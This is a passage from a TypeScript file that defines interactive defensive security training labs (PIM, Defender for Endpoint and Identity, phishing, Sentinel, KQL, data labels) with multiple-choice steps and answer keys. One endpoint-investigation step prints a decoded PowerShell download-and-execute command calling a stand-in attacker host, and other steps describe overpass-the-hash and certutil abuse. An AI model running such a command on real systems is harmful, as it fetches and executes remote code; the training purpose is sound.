            correct: 'Correct! Justification lets approvers make informed decisions and creates audit evidence.',
            incorrect: 'Justification provides context for approval decisions and audit purposes.'
          }
        },
        learningOutcome: 'Configure approval workflows'
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'Activate a Role',
        instruction: 'You need to make a security configuration change requiring Global Admin.\n\nActivation request:\n• Role: Global Administrator\n• Duration: 2 hours\n• Justification: "Security incident #4521 - need to configure CA policy to block compromised IP range"\n\nRequest submitted. Approver reviews. What should they verify?',
        validation: {
          type: 'select',
          options: [
            { id: 'verify-incident', label: 'Verify incident #4521 exists and requires this access level', isCorrect: true },
            { id: 'auto-approve', label: 'Just approve - it\'s a known admin', isCorrect: false },
            { id: 'check-schedule', label: 'Check if it\'s during business hours', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Approvers should validate the justification - confirm the incident exists and that Global Admin is actually needed.',
            incorrect: 'Always verify justification. Does the stated reason exist? Does it require this access level?'
          }
        },
        learningOutcome: 'Validate activation requests properly'
      },
      {
        id: 5,
        phase: 'interpret',
        title: 'Access Review',
        instruction: 'Quarterly access review for Global Admin eligible users:\n\n• user1@contoso.com - Last activation: 2 days ago\n• user2@contoso.com - Last activation: 45 days ago\n• user3@contoso.com - Last activation: 180 days ago\n• user4@contoso.com - Last activation: Never\n\nWhich users should be removed from eligibility?',
        validation: {
          type: 'select',
          options: [
            { id: 'user3-user4', label: 'user3 (180 days) and user4 (never) - eligibility not being used', isCorrect: true },
            { id: 'user4-only', label: 'Only user4 - never activated', isCorrect: false },
            { id: 'keep-all', label: 'Keep all - they might need it', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! 180 days and never activated suggests they don\'t need this access. Remove eligibility.',
            incorrect: 'Unused eligibility should be removed. Both 180 days and never activated indicate unnecessary access.'
          }
        },
        learningOutcome: 'Conduct meaningful access reviews'
      },
      {
        id: 6,
        phase: 'takeaway',
        title: 'Lab Complete - PIM Just-in-Time Access',
        instruction: 'Standing admin access is now eliminated.\n\nKEY LESSONS:\n✓ Standing access = permanent target\n✓ PIM uses Eligible (can request) vs Active (currently has)\n✓ 8-hour activation duration is recommended\n✓ Approval + justification creates accountability\n✓ Quarterly reviews remove unused eligibility',
        learningOutcome: 'Mastered PIM just-in-time access',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: PIM Just-in-Time Access',
          '[LAB] =============================================',
          '[LAB] Achievement Unlocked: Privilege Protector 👑'
        ]
      }
    ]
  }
];

// ============================================================================
// STAGE 2: THREAT PROTECTION (Modules 205-209)
// ============================================================================

export const module205Labs: LabDefinition[] = [
  {
    id: 'lab-m205-mde-investigation',
    title: 'Defender for Endpoint Alert Investigation',
    description: 'Investigate endpoint security alerts using device timeline, process tree, and evidence collection in Microsoft Defender for Endpoint.',
    moduleId: 205,
    difficulty: 'intermediate',
    duration: 45,
    objectives: [
      'Navigate MDE portal and alert queue',
      'Analyze device timeline for attack reconstruction',
      'Execute response actions on compromised endpoints',
      'Write basic KQL hunting queries'
    ],
    prerequisites: [],
    passingScore: 75,
    tags: ['mde', 'edr', 'investigation', 'sc-200'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Endpoint Detection and Response',
        instruction: 'Microsoft Defender for Endpoint (MDE) provides:\n\n• Continuous endpoint monitoring\n• Behavioral detection of attacks\n• Automated investigation and response\n• Threat intelligence integration\n• Response actions: isolate, scan, collect\n\nEndpoints are where attacks execute. EDR catches them.',
        learningOutcome: 'Understand EDR role in security',
        terminalOutput: [
          '[MDE] Microsoft Defender for Endpoint:',
          '[MDE] Endpoints monitored: 3,200',
          '[MDE] Alerts (24h): 47 High, 128 Medium, 340 Low',
          '[MDE] Automated investigations: 23 active',
          '[MDE] Response actions available: Isolate, Scan, Collect'
        ]
      },
      {
        id: 1,
        phase: 'tool_intro',
        title: 'Device Timeline',
        instruction: 'The Device Timeline shows EVERYTHING that happened on an endpoint:\n\n• Process executions\n• Network connections\n• File operations\n• Registry changes\n• User logons\n\nTimeline is chronological. Filter by time range and event type to find attack chain.',
        learningOutcome: 'Know device timeline capabilities',
        terminalOutput: [
          '[TIMELINE] Device: FINSVR01.contoso.local',
          '[TIMELINE] Events available: 847,291 (last 30 days)',
          '[TIMELINE] Process events: 124,500',
          '[TIMELINE] Network events: 312,000',
          '[TIMELINE] File events: 410,791'
        ]
      },
      {
        id: 2,
        phase: 'guided',
        title: 'Triage the Alert',
        instruction: 'High severity alert on FINSVR01:\n\n"Suspicious PowerShell command line"\n• Time: 2024-01-15 14:32:15\n• User: svc_backup (service account)\n• Command: powershell -enc <base64>\n\nBase64 encoding hides the actual command. What\'s your first action?',
        validation: {
          type: 'select',
          options: [
            { id: 'decode', label: 'Decode the base64 to see the actual command', isCorrect: true },
            { id: 'isolate', label: 'Immediately isolate the server', isCorrect: false },
            { id: 'close', label: 'Close as false positive - it\'s a service account', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Decode first to understand what the command does. Then decide on response.',
            incorrect: 'Decode the base64 first. You need to know what the command does before deciding on response.'
          }
        },
        learningOutcome: 'Start investigation by understanding the alert'
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Analyze the Command',
        instruction: 'Decoded PowerShell command:\n\nIEX (New-Object Net.WebClient).DownloadString(\'http://evil.attacker.com/payload.ps1\')\n\nThis downloads and executes code from an external URL. What does this indicate?',
        validation: {
          type: 'select',
          options: [
            { id: 'malicious', label: 'Malicious - downloading and executing remote code', isCorrect: true },
            { id: 'normal', label: 'Normal admin activity', isCorrect: false },
            { id: 'unknown', label: 'Need more information', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! IEX + DownloadString from external URL is a classic malware delivery technique.',
            incorrect: 'This is a well-known attack pattern: download and execute remote payload. Definitely malicious.'
          }
        },
        learningOutcome: 'Recognize malicious PowerShell patterns',
        consequence: {
          correct: { message: 'Attack correctly identified', terminalOutput: ['[ALERT] CONFIRMED: Malicious PowerShell execution', '[ALERT] Attack pattern: Remote payload download'] },
          incorrect: { message: 'Missed active attack', riskScoreChange: 20 }
        }
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'Device Timeline Analysis',
        instruction: 'Examining timeline before and after the alert (14:32:15):\n\n14:30:01 - RDP logon from 10.10.5.22\n14:31:45 - cmd.exe spawned\n14:32:10 - powershell.exe spawned from cmd.exe\n14:32:15 - [ALERT] Base64 encoded command\n14:32:18 - Network connection to evil.attacker.com\n14:33:00 - New scheduled task created\n\nWhat\'s the attack entry point?',
        validation: {
          type: 'select',
          options: [
            { id: 'rdp', label: 'RDP logon from 10.10.5.22 - attacker accessed via RDP', isCorrect: true },
            { id: 'powershell', label: 'PowerShell execution', isCorrect: false },
            { id: 'scheduled-task', label: 'Scheduled task creation', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! The RDP logon is the initial access. Everything else follows from that entry.',
            incorrect: 'Follow the timeline backwards. The RDP logon at 14:30:01 is where the attacker got in.'
          }
        },
        learningOutcome: 'Trace attack chain to initial access'
      },
      {
        id: 5,
        phase: 'hands_on',
        title: 'Response Action',
        instruction: 'Confirmed attack on FINSVR01:\n• Attacker has RDP access\n• Malware likely downloaded\n• Persistence established (scheduled task)\n\nThe server hosts critical financial data. What response action is needed?',
        validation: {
          type: 'select',
          options: [
            { id: 'isolate', label: 'Isolate the device - contain the threat while preserving evidence', isCorrect: true },
            { id: 'scan', label: 'Run antivirus scan', isCorrect: false },
            { id: 'reboot', label: 'Reboot the server', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Isolation stops lateral movement while keeping the device on for forensics.',
            incorrect: 'Isolation is the critical action. It stops the attack while preserving evidence.'
          }
        },
        learningOutcome: 'Execute appropriate response action',
        consequence: {
          correct: { message: 'Device isolated', terminalOutput: ['[RESPONSE] FINSVR01 isolated from network', '[RESPONSE] Lateral movement blocked', '[RESPONSE] Evidence preserved for investigation'] },
          incorrect: { message: 'Attack spreading - lateral movement possible', riskScoreChange: 25 }
        }
      },
      {
        id: 6,
        phase: 'interpret',
        title: 'Investigation Summary',
        instruction: 'Compile the incident summary:\n\n• Initial Access: RDP from 10.10.5.22 using svc_backup credentials\n• Execution: PowerShell download cradle\n• C2: evil.attacker.com\n• Persistence: Scheduled task\n• Impact: Financial server potentially compromised\n\nWhat\'s the next investigation priority?',
        validation: {
          type: 'select',
          options: [
            { id: 'lateral', label: 'Check if 10.10.5.22 is compromised and look for lateral movement', isCorrect: true },
            { id: 'clean', label: 'Clean FINSVR01 and restore', isCorrect: false },
            { id: 'report', label: 'Write the final report', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! The attacker came from 10.10.5.22. That device is likely compromised too. Check scope.',
            incorrect: '10.10.5.22 is likely the attacker\'s previous victim. Investigate scope before cleanup.'
          }
        },
        learningOutcome: 'Determine scope of compromise'
      },
      {
        id: 7,
        phase: 'takeaway',
        title: 'Lab Complete - MDE Investigation',
        instruction: 'You investigated a real attack pattern.\n\nKEY LESSONS:\n✓ Decode obfuscated commands before deciding\n✓ Device timeline shows full attack chain\n✓ Trace backwards to find initial access\n✓ Isolate to contain while preserving evidence\n✓ Always check for lateral movement',
        learningOutcome: 'Mastered MDE alert investigation',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: MDE Alert Investigation',
          '[LAB] =============================================',
          '[LAB] Achievement Unlocked: Endpoint Defender 🛡️'
        ]
      }
    ]
  }
];

export const module206Labs: LabDefinition[] = [
  {
    id: 'lab-m206-mdi-identity-attack',
    title: 'Defender for Identity - Identity Attack Detection',
    description: 'Detect and investigate identity-based attacks on Active Directory using Microsoft Defender for Identity.',
    moduleId: 206,
    difficulty: 'intermediate',
    duration: 40,
    objectives: [
      'Understand identity attack patterns',
      'Investigate MDI alerts for credential attacks',
      'Identify lateral movement paths',
      'Respond to domain dominance attempts'
    ],
    prerequisites: [],
    passingScore: 75,
    tags: ['mdi', 'identity', 'active-directory', 'sc-200'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Active Directory - Crown Jewel',
        instruction: 'Active Directory is the #1 target in enterprise attacks:\n\n• Controls all user authentication\n• Stores privileged credentials\n• Manages group memberships\n• Domain Admin = total control\n\nDefender for Identity monitors AD for attack patterns.',
        learningOutcome: 'Understand AD as attack target',
        terminalOutput: [
          '[MDI] Microsoft Defender for Identity:',
          '[MDI] Domain Controllers monitored: 4',
          '[MDI] Users tracked: 2,500',
          '[MDI] Alerts (24h): 8 High, 23 Medium',
          '[MDI] Attack types detected: Recon, Credential theft, Lateral movement'
        ]
      },
      {
        id: 1,
        phase: 'guided',
        title: 'Reconnaissance Alert',
        instruction: 'MDI Alert: "Reconnaissance using directory services enumeration"\n\nSource: WORKSTATION42\nUser: john.smith\nQuery: All users with "admin" in name\n\nIs this suspicious?',
        validation: {
          type: 'select',
          options: [
            { id: 'suspicious', label: 'Yes - normal users don\'t enumerate admin accounts', isCorrect: true },
            { id: 'normal', label: 'No - users search the directory regularly', isCorrect: false },
            { id: 'depends', label: 'Depends on john.smith\'s role', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Searching for "admin" accounts is a classic reconnaissance step. Attackers map privileged accounts.',
            incorrect: 'Querying for admin accounts is abnormal. This is attacker reconnaissance.'
          }
        },
        learningOutcome: 'Recognize reconnaissance patterns'
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Credential Attack Detection',
        instruction: 'MDI Alert: "Suspected overpass-the-hash attack"\n\nSource: WORKSTATION42\nTarget: Domain Controller\nDetails: Authentication using NTLM hash without knowing password\n\nThe same workstation from the recon alert. What happened?',
        validation: {
          type: 'select',
          options: [
            { id: 'hash-stolen', label: 'Attacker stole NTLM hash from memory and used it to authenticate', isCorrect: true },
            { id: 'password', label: 'User logged in with password', isCorrect: false },
            { id: 'false-positive', label: 'Likely false positive', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Overpass-the-hash: attacker dumps hashes from memory, uses them to get Kerberos tickets.',
            incorrect: 'This is credential theft. The attacker used a stolen hash to authenticate.'
          }
        },
        learningOutcome: 'Understand credential attack techniques',
        consequence: {
          correct: { message: 'Attack pattern recognized', terminalOutput: ['[MDI] Attack chain: Recon → Credential theft', '[MDI] Attacker is escalating privileges'] },
          incorrect: { message: 'Missed credential theft attack', riskScoreChange: 15 }
        }
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Lateral Movement Path',
        instruction: 'MDI shows the attacker\'s path:\n\nWORKSTATION42 (john.smith)\n  → APPSERVER01 (local admin)\n    → DBSERVER03 (service account)\n      → DC01 (backup operator)\n\nThe attacker is 1 hop from a domain controller with a privileged group. What\'s the risk?',
        validation: {
          type: 'select',
          options: [
            { id: 'domain-takeover', label: 'Backup Operators can extract domain credentials - path to domain takeover', isCorrect: true },
            { id: 'limited', label: 'Backup Operators have limited access', isCorrect: false },
            { id: 'stopped', label: 'Attack is contained', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Backup Operators can access sensitive files. Combined with DC access, attacker can extract NTDS.dit and own the domain.',
            incorrect: 'Backup Operators on a DC can lead to full domain compromise. This is critical.'
          }
        },
        learningOutcome: 'Assess lateral movement risk'
      },
      {
        id: 4,
        phase: 'interpret',
        title: 'Response Priority',
        instruction: 'Active attack in progress:\n• Attacker on WORKSTATION42, APPSERVER01, DBSERVER03\n• One hop from Domain Controller\n• Using stolen credentials\n\nImmediate actions needed. Prioritize:',
        validation: {
          type: 'select',
          options: [
            { id: 'disable-accounts', label: 'Disable compromised accounts AND isolate infected systems', isCorrect: true },
            { id: 'monitor', label: 'Continue monitoring to gather evidence', isCorrect: false },
            { id: 'dc-only', label: 'Protect DC only - highest value target', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Disable accounts to stop credential use. Isolate systems to stop lateral movement. Do both simultaneously.',
            incorrect: 'Active attack = immediate response. Disable accounts AND isolate systems.'
          }
        },
        learningOutcome: 'Execute identity attack response',
        consequence: {
          correct: { message: 'Attack contained', terminalOutput: ['[RESPONSE] Compromised accounts disabled', '[RESPONSE] Systems isolated', '[RESPONSE] Lateral movement stopped'] },
          incorrect: { message: 'Attack reached Domain Controller', riskScoreChange: 30 }
        }
      },
      {
        id: 5,
        phase: 'takeaway',
        title: 'Lab Complete - Identity Attack Detection',
        instruction: 'You stopped an Active Directory attack.\n\nKEY LESSONS:\n✓ AD is the ultimate target - protect it\n✓ Reconnaissance is the first attack phase\n✓ Credential attacks (pass-the-hash, overpass-the-hash) are common\n✓ MDI shows lateral movement paths\n✓ Disable accounts + isolate systems simultaneously',
        learningOutcome: 'Mastered identity attack detection',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: Identity Attack Detection',
          '[LAB] =============================================',
          '[LAB] Achievement Unlocked: Identity Guardian 🔐'
        ]
      }
    ]
  }
];

// Modules 207-220 - Condensed definitions
export const module207Labs: LabDefinition[] = [
  {
    id: 'lab-m207-email-investigation',
    title: 'Defender for Office 365 - Phishing Investigation',
    description: 'Investigate phishing campaigns using Threat Explorer and email entity analysis.',
    moduleId: 207,
    difficulty: 'intermediate',
    duration: 35,
    objectives: ['Analyze phishing emails', 'Use Threat Explorer', 'Trace email delivery', 'Remediate phishing campaigns'],
    prerequisites: [],
    passingScore: 75,
    tags: ['mdo', 'phishing', 'email', 'sc-200'],
    steps: [
      { id: 0, phase: 'concept', title: 'Email Threat Landscape', instruction: '91% of cyberattacks start with phishing. Defender for Office 365 protects email with Safe Attachments, Safe Links, and anti-phishing. Threat Explorer lets you hunt for email threats.', learningOutcome: 'Understand email threats', terminalOutput: ['[MDO] Email protection active', '[MDO] Phishing attempts (24h): 847 blocked'] },
      { id: 1, phase: 'hands_on', title: 'Investigate Phishing Report', instruction: 'User reports suspicious email claiming to be from IT Support asking for password verification. Extract IOCs: sender domain, URLs, attachment hashes.', validation: { type: 'select', options: [{ id: 'extract', label: 'Extract sender domain, check URL reputation, analyze attachment', isCorrect: true }, { id: 'delete', label: 'Just delete the email', isCorrect: false }], feedback: { correct: 'Correct! Extract IOCs to search for other recipients.', incorrect: 'IOC extraction helps find all affected users.' } }, learningOutcome: 'Extract IOCs from phishing' },
      { id: 2, phase: 'hands_on', title: 'Campaign Scope', instruction: 'Threat Explorer shows the phishing sender sent to 45 users. 12 clicked the link. What\'s the priority action?', validation: { type: 'select', options: [{ id: 'reset', label: 'Force password reset for 12 clickers and scan their devices', isCorrect: true }, { id: 'block', label: 'Block the sender domain', isCorrect: false }], feedback: { correct: 'Correct! Clickers may be compromised. Secure their accounts first.', incorrect: 'Account security for clickers is the priority.' } }, learningOutcome: 'Respond to phishing campaign' },
      { id: 3, phase: 'takeaway', title: 'Lab Complete', instruction: 'You investigated a phishing campaign and secured affected users.', learningOutcome: 'Mastered email investigation', terminalOutput: ['[LAB] LAB COMPLETE: Phishing Investigation', '[LAB] Achievement: Email Defender 📧'] }
    ]
  }
];

export const module208Labs: LabDefinition[] = [
  {
    id: 'lab-m208-cloud-apps',
    title: 'Defender for Cloud Apps - Shadow IT Discovery',
    description: 'Discover and govern shadow IT using Microsoft Defender for Cloud Apps.',
    moduleId: 208,
    difficulty: 'intermediate',
    duration: 35,
    objectives: ['Discover shadow IT apps', 'Assess cloud app risk', 'Create governance policies', 'Investigate anomalous behavior'],
    prerequisites: [],
    passingScore: 75,
    tags: ['mdca', 'casb', 'shadow-it', 'sc-200'],
    steps: [
      { id: 0, phase: 'concept', title: 'Shadow IT Risk', instruction: 'Users adopt cloud apps without IT approval. Defender for Cloud Apps discovers 1,000+ apps in typical enterprise. Shadow IT bypasses security controls.', learningOutcome: 'Understand shadow IT risk', terminalOutput: ['[MDCA] Cloud apps discovered: 1,247', '[MDCA] Unsanctioned apps: 892', '[MDCA] High-risk apps: 156'] },
      { id: 1, phase: 'hands_on', title: 'Risk Assessment', instruction: 'Discovered app "FileSharePro" used by Finance. Risk score: 3/10 (high risk). No encryption, data center in non-compliant country. Recommendation?', validation: { type: 'select', options: [{ id: 'block', label: 'Block and provide secure alternative', isCorrect: true }, { id: 'allow', label: 'Allow - Finance needs it', isCorrect: false }], feedback: { correct: 'Correct! High-risk app with sensitive data = block and migrate.', incorrect: 'Business need doesn\'t override security risk. Provide alternative.' } }, learningOutcome: 'Make risk-based governance decisions' },
      { id: 2, phase: 'takeaway', title: 'Lab Complete', instruction: 'You discovered and governed shadow IT.', learningOutcome: 'Mastered CASB', terminalOutput: ['[LAB] LAB COMPLETE: Shadow IT Discovery', '[LAB] Achievement: Cloud Guardian ☁️'] }
    ]
  }
];

export const module209Labs: LabDefinition[] = [
  {
    id: 'lab-m209-xdr-incident',
    title: 'Microsoft 365 Defender - XDR Incident Investigation',
    description: 'Investigate a cross-domain attack using unified XDR capabilities in Microsoft 365 Defender.',
    moduleId: 209,
    difficulty: 'advanced',
    duration: 50,
    objectives: ['Understand XDR correlation', 'Investigate multi-domain incidents', 'Use attack story visualization', 'Execute coordinated response'],
    prerequisites: ['lab-m205-mde-investigation', 'lab-m206-mdi-identity-attack', 'lab-m207-email-investigation'],
    passingScore: 80,
    tags: ['xdr', 'm365d', 'incident', 'sc-200'],
    steps: [
      { id: 0, phase: 'concept', title: 'Extended Detection and Response', instruction: 'XDR correlates signals across email, endpoint, identity, and cloud apps. One incident view instead of siloed alerts. Attack story shows full kill chain.', learningOutcome: 'Understand XDR value', terminalOutput: ['[XDR] Microsoft 365 Defender', '[XDR] Correlated incidents: 47', '[XDR] Alerts unified from: MDE, MDI, MDO, MDCA'] },
      { id: 1, phase: 'hands_on', title: 'Multi-Domain Attack', instruction: 'Incident shows: 1) Phishing email received 2) User clicked link 3) Credential harvested 4) Attacker signed in from foreign IP 5) Lateral movement to file server. This is the full attack chain. What\'s most important about XDR view?', validation: { type: 'select', options: [{ id: 'unified', label: 'Single view across domains - faster understanding and response', isCorrect: true }, { id: 'alerts', label: 'More alerts to review', isCorrect: false }], feedback: { correct: 'Correct! XDR connects the dots automatically. Without it, you\'d investigate each piece separately.', incorrect: 'XDR value is unified view and correlation.' } }, learningOutcome: 'See XDR correlation value' },
      { id: 2, phase: 'takeaway', title: 'Lab Complete', instruction: 'You investigated a cross-domain attack with XDR.', learningOutcome: 'Mastered XDR', terminalOutput: ['[LAB] LAB COMPLETE: XDR Investigation', '[LAB] Achievement: XDR Expert 🔗'] }
    ]
  }
];

// ============================================================================
// STAGE 3: SECURITY OPERATIONS (Modules 210-213)
// ============================================================================

export const module210Labs: LabDefinition[] = [
  {
    id: 'lab-m210-sentinel-basics',
    title: 'Microsoft Sentinel Fundamentals',
    description: 'Navigate Microsoft Sentinel workspace, understand data connectors, and explore the SIEM/SOAR platform.',
    moduleId: 210,
    difficulty: 'intermediate',
    duration: 40,
    objectives: ['Navigate Sentinel workspace', 'Understand data connectors', 'Explore log tables', 'Write basic KQL queries'],
    prerequisites: [],
    passingScore: 75,
    tags: ['sentinel', 'siem', 'kql', 'sc-200'],
    steps: [
      { id: 0, phase: 'concept', title: 'Cloud-Native SIEM', instruction: 'Microsoft Sentinel is cloud-native SIEM + SOAR. Collects logs from any source. Uses KQL for queries. Built-in AI and automation.', learningOutcome: 'Understand Sentinel capabilities', terminalOutput: ['[SENTINEL] Microsoft Sentinel', '[SENTINEL] Data ingestion: 50 GB/day', '[SENTINEL] Data connectors: 45 active', '[SENTINEL] Analytics rules: 180'] },
      { id: 1, phase: 'hands_on', title: 'Explore Log Tables', instruction: 'Key Sentinel tables: SecurityEvent (Windows), Syslog (Linux), SigninLogs (Entra), DeviceEvents (MDE). Which table has failed login attempts to Windows servers?', validation: { type: 'select', options: [{ id: 'security', label: 'SecurityEvent - Windows Security logs', isCorrect: true }, { id: 'signin', label: 'SigninLogs - Entra sign-ins', isCorrect: false }], feedback: { correct: 'Correct! SecurityEvent contains Windows Security logs including Event ID 4625 (failed logon).', incorrect: 'SigninLogs is for Entra ID. Windows logs are in SecurityEvent.' } }, learningOutcome: 'Know key log tables' },
      { id: 2, phase: 'hands_on', title: 'Basic KQL Query', instruction: 'Write a query to find failed Windows logons in the last 24 hours:\n\nSecurityEvent\n| where TimeGenerated > ago(24h)\n| where EventID == 4625\n| summarize FailedAttempts = count() by TargetAccount\n\nWhat does "summarize" do?', validation: { type: 'select', options: [{ id: 'aggregate', label: 'Aggregates (groups and counts) results', isCorrect: true }, { id: 'filter', label: 'Filters the results', isCorrect: false }], feedback: { correct: 'Correct! Summarize aggregates data - here counting failed attempts per account.', incorrect: 'Summarize groups and aggregates. Where filters.' } }, learningOutcome: 'Write basic KQL' },
      { id: 3, phase: 'takeaway', title: 'Lab Complete', instruction: 'You navigated Sentinel and wrote KQL.', learningOutcome: 'Mastered Sentinel basics', terminalOutput: ['[LAB] LAB COMPLETE: Sentinel Fundamentals', '[LAB] Achievement: SIEM Navigator 📊'] }
    ]
  }
];

export const module211Labs: LabDefinition[] = [
  {
    id: 'lab-m211-analytics-rules',
    title: 'Sentinel Analytics Rules',
    description: 'Create and tune analytics rules for threat detection in Microsoft Sentinel.',
    moduleId: 211,
    difficulty: 'intermediate',
    duration: 45,
    objectives: ['Create scheduled analytics rules', 'Map rules to MITRE ATT&CK', 'Tune rules to reduce false positives', 'Understand rule templates'],
    prerequisites: ['lab-m210-sentinel-basics'],
    passingScore: 75,
    tags: ['sentinel', 'analytics', 'detection', 'sc-200'],
    steps: [
      { id: 0, phase: 'concept', title: 'Detection Engineering', instruction: 'Analytics rules detect threats in your data. Scheduled rules run KQL queries periodically. Alert rules create incidents. Mapping to MITRE ATT&CK shows what you detect.', learningOutcome: 'Understand analytics rules', terminalOutput: ['[ANALYTICS] Rule types: Scheduled, NRT, Fusion, ML', '[ANALYTICS] Active rules: 180', '[ANALYTICS] MITRE coverage: 65%'] },
      { id: 1, phase: 'hands_on', title: 'Create Detection Rule', instruction: 'Create rule for brute force detection: More than 10 failed logins from same IP in 5 minutes. What\'s the right threshold?', validation: { type: 'select', options: [{ id: 'balance', label: '10 in 5 minutes - balances detection and false positives', isCorrect: true }, { id: 'low', label: '3 in 10 minutes - catch everything', isCorrect: false }], feedback: { correct: 'Correct! Too low = noise. 10 in 5 minutes catches attacks without alert fatigue.', incorrect: 'Threshold too low causes alert fatigue. Balance sensitivity and noise.' } }, learningOutcome: 'Set appropriate detection thresholds' },
      { id: 2, phase: 'takeaway', title: 'Lab Complete', instruction: 'You created threat detection rules.', learningOutcome: 'Mastered analytics rules', terminalOutput: ['[LAB] LAB COMPLETE: Analytics Rules', '[LAB] Achievement: Detection Engineer 🎯'] }
    ]
  }
];

export const module212Labs: LabDefinition[] = [
  {
    id: 'lab-m212-sentinel-soar',
    title: 'Sentinel Automation with Playbooks',
    description: 'Create automation playbooks to respond to security incidents automatically.',
    moduleId: 212,
    difficulty: 'intermediate',
    duration: 40,
    objectives: ['Understand SOAR capabilities', 'Create automation playbooks', 'Trigger playbooks from analytics rules', 'Build common response automations'],
    prerequisites: ['lab-m211-analytics-rules'],
    passingScore: 75,
    tags: ['sentinel', 'soar', 'automation', 'sc-200'],
    steps: [
      { id: 0, phase: 'concept', title: 'Security Orchestration', instruction: 'SOAR automates repetitive tasks. Playbooks are Logic Apps triggered by incidents. Common automations: enrich alerts, block IPs, disable accounts, create tickets.', learningOutcome: 'Understand SOAR', terminalOutput: ['[SOAR] Playbooks active: 23', '[SOAR] Automations triggered (24h): 147', '[SOAR] Time saved: 12 analyst hours'] },
      { id: 1, phase: 'hands_on', title: 'Auto-Enrichment Playbook', instruction: 'Create playbook that automatically enriches IP alerts with geo-location and threat intel. What trigger should you use?', validation: { type: 'select', options: [{ id: 'alert', label: 'When alert is created', isCorrect: true }, { id: 'scheduled', label: 'On a schedule', isCorrect: false }], feedback: { correct: 'Correct! Trigger on alert creation for immediate enrichment.', incorrect: 'Alert trigger ensures immediate enrichment.' } }, learningOutcome: 'Build enrichment automation' },
      { id: 2, phase: 'takeaway', title: 'Lab Complete', instruction: 'You created SOAR automations.', learningOutcome: 'Mastered SOAR', terminalOutput: ['[LAB] LAB COMPLETE: Sentinel Automation', '[LAB] Achievement: Automation Architect ⚙️'] }
    ]
  }
];

export const module213Labs: LabDefinition[] = [
  {
    id: 'lab-m213-threat-hunting',
    title: 'Proactive Threat Hunting',
    description: 'Hunt for threats proactively using KQL, hunting queries, and Sentinel notebooks.',
    moduleId: 213,
    difficulty: 'advanced',
    duration: 50,
    objectives: ['Understand hunting methodology', 'Write hunting queries', 'Use bookmarks and livestream', 'Create hunting hypotheses'],
    prerequisites: ['lab-m210-sentinel-basics'],
    passingScore: 80,
    tags: ['sentinel', 'hunting', 'kql', 'sc-200'],
    steps: [
      { id: 0, phase: 'concept', title: 'Proactive vs Reactive', instruction: 'Detection rules are reactive - they alert after patterns match. Hunting is proactive - you search for threats that evade detection. Hypothesis-driven: "Attackers might be using X technique."', learningOutcome: 'Understand hunting value', terminalOutput: ['[HUNTING] Hunting queries: 85', '[HUNTING] Bookmarked findings: 23', '[HUNTING] Hunts led to rules: 12'] },
      { id: 1, phase: 'hands_on', title: 'Hunt for Living-off-the-Land', instruction: 'Hypothesis: Attackers using LOLBins (living-off-the-land binaries). Hunt for suspicious use of certutil.exe to download files.', validation: { type: 'select', options: [{ id: 'hunt', label: 'Query DeviceProcessEvents for certutil with URL patterns', isCorrect: true }, { id: 'block', label: 'Block certutil entirely', isCorrect: false }], feedback: { correct: 'Correct! Search for anomalous certutil usage - downloading files is suspicious.', incorrect: 'Certutil has legitimate uses. Hunt for abuse, don\'t block entirely.' } }, learningOutcome: 'Hunt for attack techniques' },
      { id: 2, phase: 'takeaway', title: 'Lab Complete', instruction: 'You hunted proactively for threats.', learningOutcome: 'Mastered threat hunting', terminalOutput: ['[LAB] LAB COMPLETE: Threat Hunting', '[LAB] Achievement: Threat Hunter 🔍'] }
    ]
  }
];

// ============================================================================
// STAGE 4: INFORMATION PROTECTION (Modules 214-216)
// ============================================================================

export const module214Labs: LabDefinition[] = [
  {
    id: 'lab-m214-sensitivity-labels',
    title: 'Sensitivity Labels and Classification',
    description: 'Implement sensitivity labels to classify and protect organizational data.',
    moduleId: 214,
    difficulty: 'intermediate',
    duration: 35,
    objectives: ['Create sensitivity labels', 'Apply labels to content', 'Configure label policies', 'Understand protection settings'],
    prerequisites: [],
    passingScore: 75,
    tags: ['purview', 'dlp', 'classification', 'sc-400'],
    steps: [
      { id: 0, phase: 'concept', title: 'Data Classification', instruction: 'Sensitivity labels classify and protect data. Labels persist with the content. Protection includes encryption, watermarks, access restrictions. Know your data before you can protect it.', learningOutcome: 'Understand sensitivity labels', terminalOutput: ['[PURVIEW] Sensitivity labels: 5 configured', '[PURVIEW] Labeled content: 2.3M items', '[PURVIEW] Labels: Public, Internal, Confidential, Highly Confidential'] },
      { id: 1, phase: 'hands_on', title: 'Design Label Taxonomy', instruction: 'Design labels for your organization. What should "Highly Confidential" include?', validation: { type: 'select', options: [{ id: 'encrypt', label: 'Encryption + access restrictions + watermark', isCorrect: true }, { id: 'watermark', label: 'Just a watermark', isCorrect: false }], feedback: { correct: 'Correct! Highest sensitivity = maximum protection. Encryption prevents unauthorized access.', incorrect: 'Highly Confidential needs encryption, not just visual marking.' } }, learningOutcome: 'Design protection appropriate to classification' },
      { id: 2, phase: 'takeaway', title: 'Lab Complete', instruction: 'You implemented data classification.', learningOutcome: 'Mastered sensitivity labels', terminalOutput: ['[LAB] LAB COMPLETE: Sensitivity Labels', '[LAB] Achievement: Data Classifier 🏷️'] }
    ]
  }
];

export const module215Labs: LabDefinition[] = [
  {
    id: 'lab-m215-dlp-policies',
    title: 'Data Loss Prevention Policies',
    description: 'Create DLP policies to prevent sensitive data from leaving the organization.',
    moduleId: 215,
    difficulty: 'intermediate',
    duration: 40,
